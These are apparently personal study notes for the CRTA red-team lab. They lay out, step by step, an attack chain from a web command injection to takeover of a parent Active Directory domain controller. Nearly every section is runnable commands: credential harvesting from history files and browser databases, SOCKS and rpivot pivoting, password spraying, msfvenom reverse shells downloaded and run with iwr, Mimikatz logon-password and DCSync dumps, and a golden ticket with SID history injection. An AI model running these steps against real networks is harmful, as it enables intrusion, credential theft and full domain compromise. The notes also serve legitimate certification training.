# CRTA Notes – Complete Brain Dump (Zero Missing Points)

## 0. Ranges & Goal Map
```
External range : 192.168.80.0/24
Internal range : 192.168.98.0/24
```

```mermaid
flowchart TD
    classDef default fill:#1f2937,stroke:#4b5563,stroke-width:2px,color:#fff
    classDef critical fill:#7f1d1d,stroke:#ef4444,stroke-width:2px,color:#fff
    A[Attack Box] -->|nmap external| B[192.168.80.10<br/>privilege]
    B -->|SSH SOCKS5 / rpivot| C[192.168.98.30<br/>john local admin]
    C -->|Mimikatz NTLM| D[192.168.98.120<br/>corpmngr local admin]
    D -->|DCSync krbtgt + SID History| E[dc01.warfare.corp<br/>Parent DC]
    B -.-> F[192.168.98.2<br/>child DC / warfare.corp]
    class C,D,E critical
```

---

## 1. Initial Access

### 1.1 Host Discovery
```sh
nmap -sn <internal-ip>          # 192.168.98.0/24
nmap -sn <external-ip>          # 192.168.80.0/24
```
- External live: `192.168.80.1`, `192.168.80.10`
- Internal range **not accessible** via external nmap scan (firewalled / not routed)

### 1.2 Service + Script Scan
```sh
nmap -sC -sV 192.168.80.10
```
→ Ports open: **22, 80, 3306**

### 1.3 Web RCE → Creds
- Command injection on web server via **email** parameter
- `/etc/passwd` → username `privilege` + password `Admin@962`
- Login:
```sh
ssh privilege@192.168.80.10
```

---

## 2. Enumeration (on privilege)

### 2.1 Setup (Critical)
- **One SSH** → manual enum
- **Second SSH** → automated + C2
- Host tools via Python HTTP server (C2):
```sh
python3 -m http.server 8000
```

### 2.2 Manual Enumerations
```sh
sudo -l
sudo su
# alternative:
sudo vi → :!/bin/bash          # command mode

ls -lah
cat .bash_history
cat .mysql_history
cat .vnc_log
ip a                           # → get other hosts connected to the machine
nmap (if installed):
nmap -sn <internal-ip-range/cidr>
nmap -sC -sV <internal-host-ip>
```

Firefox places.sqlite path:
```sh
cd .mozilla/firefox
cd *****.default-release
ls places.sqlite
sqlite3 places.sqlite
```
```sql
.tables
select * from moz_bookmarks;
```

### 2.3 Manual Results (Exact)
| Source                  | Finding                                                                 |
|-------------------------|-------------------------------------------------------------------------|
| `ip a`                  | One of the hosts present in the internal IP range                       |
| `nmap -sn`              | 3 hosts: **192.168.98.2, 192.168.98.15, 192.168.98.30**                 |
| `nmap -sC -sV` on .30   | Windows machine                                                         |
| `nmap -sC -sV` on .2    | (assumption) Domain Controller → `SERVICE` shows `DOMAIN` on tcp/53     |
| `.vnc_log`              | `child\employee` / `Doctor@963` → user `employee` is a **domain child** |
| `moz_bookmarks`         | `http://192.168.98.30/admin/index.php?user=child\john&pass=User1@#$%6` → domain child `john` / `User1@#$%6` |

### 2.4 Automated Enumerations
```sh
linpeas
```
#### Results
- `Extracting` reveals bunch of Mozilla Firefox storage extractions (cookies, databases, etc.)
- Firefox enum → go to **places.sqlite** (as found from linpeas output)
- places.sqlite contains a bunch of info like Firefox bookmarks etc. (same data as manual)

---

## 3. Pivoting & Reverse Pivoting

### Why needed
We **cannot** access the Windows machine `192.168.98.30` directly.  
Path: **host → privilege → Windows host** = **host → SOCKS PROXY → Windows host**

### 3.1 SSH Dynamic SOCKS (SOCKS5)
```sh
ssh -D <socks-port> privilege@192.168.80.10   # usually 9050
# This will connect us to privilege server
netstat -ano | grep 9050                       # confirms our machine is listening on 9050
```
```sh
proxychains nc 192.168.98.30
proxychains nmap -sT 192.168.98.30
proxychains nmap -sn 192.168.98.30
```

### 3.2 rpivot (when needed)
- Both machines (attackbox + compromised SSH server) **must have same Python version**
- In rpivot we are the **server**, target is the **client**
- `wget rpivot.zip` → get `rpivot-master`

Attackbox (server):
```sh
python2 server.py --server-port 9980 --server-ip 0.0.0.0 --proxy-ip 127.0.0.1 --proxy-port 9050
```
SSH server (client):
```sh
python client.py --server-ip 10.10.200.2 --server-port 9980
```
Then proceed with proxychains enum on Windows target `192.168.98.30`

**Discrimination rule**:
- **SOCKS5** → SSH dynamic port
- **SOCKS4** → rpivot

---

## 4. Internal Access (Windows 192.168.98.30)

### 4.1 Tool Setup (Attack Box)
```sh
ssh -D 9050 privilege@192.168.80.10
netstat -ano | grep 9050

# switch to a virtual environment in Python
# install Impacket (for psexec.py)
# install CrackMapExec
apt-get install -y libssl-dev libffi-dev python-dev build-essential
git clone --recursive https://github.com/byt3bl33d3r/CrackMapExec
cd CrackMapExec
poetry install
poetry run cme
```

### 4.2 Credential Spray
```sh
# try employee / Doctor@963
proxychains poetry run cme smb 192.168.98.30 -u employee -p Doctor@963
proxychains poetry run cme smb 192.168.98.2  -u employee -p Doctor@963

# tutorial skipped 98.15 (probably because we didn’t get its status in -sC -sV scan)

# now try john / User1@#$%6
# 192.168.98.30 is pwned with domain child.warfare.corp
# 192.168.98.2 login failure
```

### 4.3 Shell via psexec
In the other terminal (Impacket env):
```sh
proxychains psexec.py 'child/john:User1@#$%6@192.168.98.30'
```
→ Gives us access to the Windows machine

### 4.4 Post-Exploit Commands & Results
```cmd
whoami
net user /dom
# user accounts of \\cdc.child.warfare.corp
# john and krbtgt present in the guest row
# admin row has corphead and corpmngr

ping cdc.child.warfare.corp
# reveals 192.168.98.120 (new IP)
# we can also ping this IP from privilege machine and it works, but nmap scan didn’t show this

net group /dom          # reveals all the groups in the domain
ping child.warfare.corp
ping warefare.corp      # gives 192.168.98.2
```

### 4.5 Faster Reverse Shell (psexec is very slow)
> Not a good OPSEC approach – do this only if you have proper evasion tactics, but for lab sakes we do it.

Attack box:
```sh
sudo snap install metasploit-framework
msfvenom --platform windows -p windows/shell_reverse_tcp LHOST=10.10.200.2 LPORT=9990 -f exe -o rev.exe
# host it: python3 -m http.server 8000
```

On target (PowerShell):
```powershell
iwr http://10.10.200.2:8000/rev.exe -OutFile C:\Users\john\Downloads\rev.exe
# go to Downloads and execute rev.exe → reverse shell from our own machine
```

### 4.6 User Analysis (Critical Discrimination)
```cmd
net user /dom
net user john /dom          # reveals that it is a domain user
net user corphead /dom      # reveals that it is a domain admin
net user corpmngr /dom      # reveals that maybe it is domain admin in some other machine

net localgroup Administrators   # this doesn’t show corpmngr user here
```
- **john** is under Administrator → **john is a local admin** → why we were able to execute psexec
- john was able to write into SMB share → that’s why we could move into target machine
- **psexec leverages SMB** to execute the commands
- john local group memberships: `*Administrators`
- john global group memberships: `*Domain Users`
- **corpmngr** local group memberships has `*Administrators` → it is admin **somewhere else**
- `net localgroup Administrators` does **not** show corpmngr → it is **not** a local admin **here**
- Therefore we **cannot** use psexec on corpmngr **from this machine**

---

## 5. Lateral Movement (to corpmngr)

```cmd
whoami /priv
cd C:\Users
# this shows that corpmngr, corphead apart from john have logged in once into the system
```

```powershell
iwr http://10.10.200.2:8000/mimikatz.exe -OutFile C:\Users\john\downloads\mimi.exe
cd Downloads
mimi.exe
sekurlsa::logonpasswords
# copy the NTLM hash of corpmngr user
```

Run cme **from our own machine** (not from the john user):
```sh
proxychains poetry run cme smb 192.168.98.2   -u corpmngr -H :<ntlm-hash>
# 192.168.98.30 is john (run ipconfig)
proxychains poetry run cme smb 192.168.98.120 -u corpmngr -H :<ntlm-hash>   # pwned!
```

```sh
proxychains psexec.py 'child/corpmngr@192.168.98.120' -hashes :<ntlm-hash>   # logon to corpmngr
```

---

## 6. Moving Child DC → Parent DC

### 6.1 Stabilised Reverse Shell on corpmngr host
```sh
# msfvenom to get revshell
# cd into corphead and iwr the revshell via PowerShell
# now we have a stabilised reverse shell
```

### 6.2 Trust Discovery
```powershell
# Download PowerView.ps1 as pv.ps1
Import-Module .\pv.ps1

Get-ADTrust -Filter *
# check if AD modules are installed → then we don’t need PowerView
# goal is to find the relation between child and parent domain (if exists)
# direction is bidirectional
# name is warfare.corp (parent domain)
# source is child.warfare.corp and it is trustedDomain

Get-DomainTrust -Filter *
# sourcename is child.warfare.corp
# targetName is warfare.corp
# child→parent , parent→child  (bidirectional)

Get-ADForest
(Get-ADForest).Domains
# trust direction is both ways
```

### 6.3 Why we can dump krbtgt here
```cmd
net localgroup Administrators
# reveals that corpmngr is local admin
# so we can get the ticket → dump domain user creds along with krbtgt hash
```
**Rule**:
- Child → Parent
- Need admin priv on child (localadmin or domain admin)
- **Only the user which is local admin on that child machine can dump the krbtgt hash**
- Any other admin user on other machine **cannot** do that
- corpmngr is already the local admin → we can proceed

### 6.4 Dump krbtgt
Option A – secretsdump (same venv as psexec.py):
```sh
# run it on 'child/corpmngr@192.168.98.120' with the NTLM hash
# it can take some time → till then exec mimi.exe on corphead
```

Option B – if you don’t get krbtgt directly (preferred on DC):
```cmd
mimi.exe          # in cmd, not PowerShell
lsadump::dcsync /domain:child.warfare.corp /user:krbtgt
```
→ Get:
- krbtgt **nthash**
- krbtgt **aes256** (`aes256-cts-hmac-sha1-96`)

### 6.5 Get SIDs (unique identifiers)
```powershell
Import-Module .\pv.ps1

# using AD modules itself:
Get-ADDomain -Server child.warfare.corp     # this gives child SID
# ParentDomain warfare.corp
# copy the DomainSID

# using PowerView:
Get-DomainSID -Domain warfare.corp          # this gives parent SID

# for more info:
Get-NetForestDomain
# gives cdc.child.warfare.corp (CHILD) and dc01.warfare.corp (PARENT)
(Get-NetForestDomain).DomainControllers
```

### 6.6 Golden Ticket + SID History Injection
Write this in your kate/notepad:
```
kerberos::golden /user:Administrator /domain:child.warfare.corp /sid:<sid of child> /sids:<sid of parent>-519 /aes256:<aeshash> /startoffset:-5 /endin:600 /renew:10080 /ptt
```
- Add RID value of **519** to SID of parent (Enterprise Admins)
- Exit mimikatz
```cmd
klist
dir \\dc01.warfare.corp\C$          # trying to access directory of domain controller
# access denied → proceed to mimikatz and paste the content
```
→ `Golden ticket for 'Administrator @ child.warfare.corp' successfully submitted to the current session`
- Note: Administrator is a new user having backward compatibility with the child

```cmd
dir \\dc01.warfare.corp\C$          # access is successful
klist                               # now the klist changes with Administrator @ child.warfare.corp
```

### 6.7 Code Execution on Parent DC
```cmd
ps.exe -accepteula \\dc01.warfare.corp cmd.exe     # this might not work

# we will create a new msfvenom binary called drev and execute it
copy drev.exe \\dc01.warfare.corp\C$\drev.exe
ps.exe -d \\dc01.warfare.corp cmd /c "C:\drev.exe"
```
→ This makes us access inside the domain controller

> **Think about the AV issues throughout the process**

---

## 7. Tool → Purpose Discrimination Table

| Tool / Technique          | Exact Purpose / When to Use                                      |
|---------------------------|------------------------------------------------------------------|
| nmap -sn                  | Host discovery (external + internal)                             |
| nmap -sC -sV              | Service + version + scripts                                      |
| email param injection     | Initial RCE on web                                               |
| sudo -l / sudo su / vi    | Local priv-esc on privilege                                      |
| .vnc_log / places.sqlite  | Credential hunting (employee + john)                             |
| linpeas                   | Automated Linux enum → confirms Firefox DBs                      |
| SSH -D                    | Dynamic SOCKS5 pivot                                             |
| rpivot (server/client)    | Reverse SOCKS4 pivot (same Python version required)              |
| proxychains               | Force traffic through SOCKS (socks5 for SSH, socks4 for rpivot)  |
| CrackMapExec (cme)        | SMB auth testing / spraying                                      |
| psexec.py                 | Impacket remote shell via SMB (needs local admin + write)        |
| msfvenom + iwr            | Faster reverse shell (lab only, OPSEC warning)                   |
| mimikatz sekurlsa         | Dump logon passwords / NTLM                                      |
| secretsdump.py / DCSync   | Dump krbtgt (only possible if local admin on the right machine)  |
| PowerView / AD modules    | Trusts, SIDs, forest, domain controllers                         |
| Golden Ticket + /sids:519 | Cross-domain escalation via SID History injection                |

---

## 8. One-Line Critical Path (Memorise)
```
External nmap → 80.10 (privilege / Admin@962)
→ manual + linpeas → employee + john creds
→ SSH SOCKS5 / rpivot → 98.30 (john local admin)
→ Mimikatz → corpmngr NTLM
→ 98.120 (corpmngr local admin)
→ DCSync krbtgt + SIDs
→ Golden Ticket + SID History (519)
→ dc01.warfare.corp (Parent DC)
```